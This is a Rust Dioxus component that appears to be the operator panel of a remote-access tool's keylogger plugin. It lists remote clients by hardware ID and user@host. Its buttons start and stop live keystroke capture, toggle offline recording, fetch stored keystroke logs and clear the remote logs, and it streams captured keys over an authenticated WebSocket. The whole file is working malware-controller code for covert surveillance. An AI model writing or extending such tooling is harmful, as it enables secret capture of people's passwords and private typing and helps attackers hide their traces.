use crate::auth_state::AuthState;
use crate::tab_state::TabState;
use dioxus::prelude::*;
use futures_util::StreamExt;
use shared::models::keylogger::KeyloggerAction;
use std::time::Duration;
use lucide_dioxus::{Keyboard, Trash2, Download, Play, Square};

#[derive(serde::Deserialize)]
struct ResultItem {
    status: String,
    data: Option<Vec<u8>>,
}

#[derive(serde::Deserialize)]
struct ResultsResponse {
    results: Vec<ResultItem>,
}

#[component]
pub fn Keylogger(hwid: String) -> Element {
    let auth = use_context::<AuthState>();
    let tab_state = use_context::<TabState>();
    let display_name = tab_state.tabs.read()
        .iter()
        .find(|t| t.client_hwid.as_deref() == Some(hwid.as_str()))
        .map(|t| {
            let user = t.client_username.as_deref().unwrap_or("Unknown");
            let host = t.client_hostname.as_deref().unwrap_or("Unknown");
            format!("{}@{}", user, host)
        })
        .unwrap_or_else(|| hwid.chars().take(8).collect::<String>());

    let mut is_live_streaming = use_signal(|| false);
    let mut is_offline_recording = use_signal(|| false);
    let mut keystrokes_stream = use_signal(|| String::new());
    let mut fetched_offline_logs = use_signal(|| String::new());
    let mut is_fetching_logs = use_signal(|| false);
    let mut ws_connected = use_signal(|| false);
    let ws_reconnect_trigger = use_signal(|| 0);
    
    // Auto-scroll the text area using a little javascript
    let _ = dioxus::prelude::document::eval(
        r#"
        if (window.__klScrollInterval) clearInterval(window.__klScrollInterval);
        window.__klScrollInterval = setInterval(() => {
            const ta = document.getElementById('keylogger-live-textarea');
            if (ta && ta.dataset.autoscroll === 'true') {
                ta.scrollTop = ta.scrollHeight;
            }
        }, 100);
        "#
    );

    let ws_hwid_effect = hwid.clone();
    let ws_auth_effect = auth.clone();

    // WebSocket for Live Streaming
    use_effect(move || {
        ws_reconnect_trigger(); // Dependency tracking
        if !is_live_streaming() {
            let _ = dioxus::prelude::document::eval("if (window.__klCleanup) window.__klCleanup();");
            ws_connected.set(false);
            return;
        }

        let api_url = AuthState::api_url();
        let ws_url = api_url.replace("http://", "ws://").replace("https://", "wss://");
        let token = ws_auth_effect.token.read().clone().unwrap_or_default();
        let hwid_url = format!("{ws_url}/api/clients/{ws_hwid_effect}/keylogger/ws?token={token}");

        let js_code = format!(
            r#"
            console.log("[Keylogger] Connecting to WS:", "{hwid_url}");
            
            let ws;
            try {{
                ws = new WebSocket("{hwid_url}");
            }} catch (e) {{
                console.error("[Keylogger] WS creation failed:", e);
                dioxus.send(JSON.stringify({{ type: "error", message: e.message || "Failed to create socket" }}));
                return;
            }}
            
            ws.onopen = () => {{
                console.log("[Keylogger] WS connected");
                dioxus.send(JSON.stringify({{ type: "connected" }}));
            }};
            
            ws.onmessage = (event) => {{
                dioxus.send(JSON.stringify({{ type: "message", text: event.data }}));
            }};
            
            ws.onclose = (event) => {{
                console.log("[Keylogger] WS closed");
                dioxus.send(JSON.stringify({{ type: "disconnected" }}));
            }};
            
            ws.onerror = (err) => {{
                console.error("[Keylogger] WS error:", err);
                dioxus.send(JSON.stringify({{ type: "error" }}));
            }};
            
            window.__klCleanup = () => {{
                if (ws) ws.close();
                window.__klCleanup = null;
            }};
            "#
        );

        let mut ev = dioxus::prelude::document::eval(&js_code);

        spawn(async move {
            while let Ok(msg_val) = ev.recv::<serde_json::Value>().await {
                if let Some(msg_str) = msg_val.as_str() {
                    if let Ok(parsed) = serde_json::from_str::<serde_json::Value>(msg_str) {
                        if let Some(msg_type) = parsed.get("type") {
                            match msg_type.as_str() {
                                Some("connected") => ws_connected.set(true),
                                Some("disconnected") | Some("error") => ws_connected.set(false),
                                Some("message") => {
                                    if let Some(text) = parsed.get("text").and_then(|t| t.as_str()) {
                                        keystrokes_stream.with_mut(|s| s.push_str(text));
                                    }
                                }
                                _ => {}
                            }
                        }
                    }
                }
            }
        });
    });

    use_drop(move || {
        let _ = dioxus::prelude::document::eval(
            r#"
            if (window.__klCleanup) window.__klCleanup();
            if (window.__klScrollInterval) {
                clearInterval(window.__klScrollInterval);
                window.__klScrollInterval = null;
            }
            "#
        );
    });

    let hwid_for_coroutine = hwid.clone();
    let action_sender = use_coroutine(move |mut rx: UnboundedReceiver<KeyloggerAction>| {
        let auth = auth.clone();
        let hwid = hwid_for_coroutine.clone();
        async move {
            let api_url = AuthState::api_url();
            while let Some(action) = rx.next().await {
                if let Some(client) = auth.api_client() {
                    let _ = client
                        .post(format!("{}/api/clients/{}/keylogger", api_url, hwid))
                        .json(&action)
                        .send()
                        .await;
                }
            }
        }
    });

    let fetch_logs = move |_| {
        let hwid_clone = hwid.clone();
        let api_url = AuthState::api_url();
        is_fetching_logs.set(true);
        action_sender.send(KeyloggerAction::FetchOfflineLogs);

        let auth = auth.clone();
        spawn(async move {
            let mut found = false;
            if let Some(client) = auth.api_client() {
                for _ in 0..10 {
                    tokio::time::sleep(Duration::from_secs(2)).await;
                    if let Ok(resp) = client.get(format!("{}/api/clients/{}/results?plugin_id=8", api_url, hwid_clone)).send().await {
                        if let Ok(results) = resp.json::<ResultsResponse>().await {
                            if let Some(res) = results.results.first() {
                                if res.status == "success" {
                                    if let Some(data) = &res.data {
                                        if let Ok(shared::models::keylogger::KeyloggerResponse::OfflineLogsFetched { data: log_data }) = bincode::deserialize(data) {
                                            if let Ok(text) = String::from_utf8(log_data) {
                                                fetched_offline_logs.set(text);
                                                found = true;
                                                break;
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
            if !found {
                fetched_offline_logs.set("Timed out waiting for offline logs. The client may be sleeping (high jitter). Please try fetching again later.".to_string());
            }
            is_fetching_logs.set(false);
        });
    };


    rsx! {
        div {
            class: "h-full flex flex-col font-['Inter'] text-[var(--text-primary)] bg-transparent",
            
            // Toolbar
            div {
                class: "flex items-center justify-between px-3 py-2 bg-[var(--surface-glass)] border-b border-[var(--border-subtle)]",
                
                // Left Side (Icon + Name)
                div {
                    class: "flex items-center gap-2",
                    Keyboard { size: 13, style: "color: var(--accent);" }
                    span {
                        class: "text-xs font-medium text-[var(--text-primary)]",
                        "{display_name}"
                    }
                    
                    div { class: "w-px h-4 bg-[var(--border-subtle)] mx-1" }
                    
                    span {
                        class: "text-[10px] flex items-center gap-1.5",
                        div {
                            class: if ws_connected() {
                                "w-1.5 h-1.5 rounded-full bg-[var(--severity-low)]"
                            } else {
                                "w-1.5 h-1.5 rounded-full bg-[var(--text-secondary)]"
                            }
                        }
                        if ws_connected() { "Live" } else { "Offline" }
                    }
                }
                
                // Right Side (Controls)
                div {
                    class: "flex items-center gap-2",
                    
                    // Live Stream Button
                    button {
                        class: "flex items-center gap-1.5 px-3 py-1 rounded text-[10px] font-medium transition-colors border-none outline-none cursor-pointer",
                        style: if is_live_streaming() {
                            "background: rgba(255, 51, 51, 0.15); color: var(--severity-high);"
                        } else {
                            "background: var(--accent-dim); color: var(--accent);"
                        },
                        onclick: move |_| {
                            let new_state = !is_live_streaming();
                            is_live_streaming.set(new_state);
                            if new_state {
                                action_sender.send(KeyloggerAction::Start);
                            } else {
                                action_sender.send(KeyloggerAction::Stop);
                            }
                        },
                        if is_live_streaming() {
                            Square { size: 12 }
                            "Stop Live"
                        } else {
                            Play { size: 12 }
                            "Start Live"
                        }
                    }

                    div { class: "w-px h-4 bg-[var(--border-subtle)] mx-1" }
                    
                    // Offline Recording Toggle
                    button {
                        class: "flex items-center gap-1.5 px-3 py-1 rounded text-[10px] font-medium transition-colors border-none outline-none cursor-pointer",
                        style: if is_offline_recording() {
                            "background: rgba(255, 51, 51, 0.15); color: var(--severity-high);"
                        } else {
                            "background: var(--surface-hover); color: var(--text-primary);"
                        },
                        onclick: move |_| {
                            let new_state = !is_offline_recording();
                            is_offline_recording.set(new_state);
                            if new_state {
                                action_sender.send(KeyloggerAction::StartOffline);
                            } else {
                                action_sender.send(KeyloggerAction::StopOffline);
                            }
                        },
                        if is_offline_recording() {
                            Square { size: 12 }
                            "Stop Offline Recording"
                        } else {
                            Play { size: 12 }
                            "Start Offline Recording"
                        }
                    }

                    // Fetch Offline Logs
                    button {
                        class: "flex items-center gap-1.5 px-3 py-1 rounded text-[10px] font-medium transition-colors border-none outline-none cursor-pointer bg-[var(--surface-hover)] text-[var(--text-primary)] hover:bg-[var(--surface-hover-subtle)]",
                        disabled: is_fetching_logs(),
                        onclick: fetch_logs,
                        Download { size: 12 }
                        if is_fetching_logs() { "Fetching..." } else { "Fetch Offline Logs" }
                    }

                    // Clear Actions
                    button {
                        class: "flex items-center justify-center w-6 h-6 rounded transition-colors bg-transparent border-none outline-none cursor-pointer text-[var(--text-secondary)] hover:bg-[rgba(239,68,68,0.1)] hover:text-[var(--severity-high)]",
                        title: "Clear Live Viewer & Remote Logs",
                        onclick: move |_| {
                            keystrokes_stream.set(String::new());
                            action_sender.send(KeyloggerAction::ClearOfflineLogs);
                            fetched_offline_logs.set(String::new());
                        },
                        Trash2 { size: 12 }
                    }
                }
            }

            // Main Content Split
            div {
                class: "flex-1 flex gap-4 p-4 bg-[#0a0a0f] overflow-hidden",
                
                // Live Stream Area
                div {
                    class: "flex-1 flex flex-col",
                    span { class: "text-xs font-medium text-[var(--text-secondary)] mb-2", "Live Stream" }
                    textarea {
                        id: "keylogger-live-textarea",
                        class: "flex-1 resize-none bg-[#111118] text-[var(--text-primary)] font-mono text-sm p-4 rounded-xl border border-[var(--border-subtle)] outline-none focus:border-[var(--accent)] transition-colors",
                        readonly: true,
                        "data-autoscroll": "true",
                        value: "{keystrokes_stream}",
                        placeholder: "Waiting for keystrokes..."
                    }
                }

                // Offline Logs Area
                if !fetched_offline_logs().is_empty() {
                    div {
                        class: "flex-1 flex flex-col",
                        div {
                            class: "flex justify-between items-center mb-2",
                            span { class: "text-xs font-medium text-[var(--text-secondary)]", "Fetched Offline Logs" }
                            button {
                                class: "text-[10px] text-[var(--text-secondary)] hover:text-[var(--text-primary)] bg-transparent border-none cursor-pointer transition-colors",
                                onclick: move |_| fetched_offline_logs.set(String::new()),
                                "Close Viewer"
                            }
                        }
                        textarea {
                            class: "flex-1 resize-none bg-[#111118] text-[#fbbf24] font-mono text-sm p-4 rounded-xl border border-[var(--border-subtle)] outline-none",
                            readonly: true,
                            value: "{fetched_offline_logs}"
                        }
                    }
                }
            }
        }
    }
}
